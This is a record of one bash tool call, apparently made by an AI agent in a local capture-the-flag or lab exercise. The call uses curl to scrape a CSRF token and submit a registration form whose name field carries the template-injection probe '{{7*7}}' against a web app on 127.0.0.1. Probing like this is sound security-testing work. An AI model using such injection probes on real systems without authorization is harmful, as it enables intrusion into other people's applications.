# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 B=http://127.0.0.1:32965; J=/tmp/cj3.txt; rm -f $J\nH1=$(curl -s -c $J $B/accounts/register/step1/)\nT1=$(echo \"$H1\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\necho T1len=${#T1}\ncurl -s -i -b $J -c $J -X POST $B/accounts/register/step1/ --data-urlencode \"csrfmiddlewaretoken=$T1\" --data-urlencode 'name={{7*7}}' --data-urlencode 'password=Passw0rd12345' | head -20\necho '====GET STEP2===='\ncurl -s -i -b $J -c $J $B/accounts/register/step2/ | head -40","timeout":40},"identifier":"debug_flow_headers"}
```

